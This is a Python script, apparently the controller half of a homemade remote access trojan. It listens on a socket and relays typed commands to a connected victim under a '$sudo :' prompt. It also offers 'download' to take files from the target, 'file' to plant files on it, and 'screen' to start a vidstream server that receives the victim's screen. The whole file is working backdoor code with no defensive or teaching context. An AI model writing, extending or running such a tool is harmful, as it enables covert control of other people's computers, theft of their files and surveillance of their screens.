import socket 
#from vidstream import StreamingServer
import keyboard
import os 
import subprocess 
from time import sleep
from vidstream import StreamingServer
#import cv2
ip = '127.0.0.1'
port = 8080

try:
  s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)

  s.bind((ip,port))
  s.listen(1)
  client,addr = s.accept()
except:
    print("connection error")
while True:
      try:
          command = input("$sudo :  ")
        
          client.sendall(command.encode())
          
          output = client.recv(1024).decode()
          print("Sent output:", output)

          if command == "download":
             t = input("enyer the file name")
             client.send(t.encode())
             q = input("enter the file ")
             v = open(q,'wb')
             p = client.recv(1024)
             a = v.write(p)
             v.close()
             
             #size = client.recv(1024)
             

          if command == "echo":
             pat = input("enter the command that u have to removed :  ")
             client.sendall(pat.encode())

          if command == "file":
           
               pa = input("enter file name ")

               g = input("enter the target file")
               client.send(g.encode())
               
               
               z = open(pa,'rb')
               x = z.read()
               client.send(x)
               z.close()
               
               

               
             #print(size)
             
          if command == "screen":
            server = StreamingServer('127.0.0.1', 9999)
            server.start_server()
      except:
          print('error')       
             
             #print(a)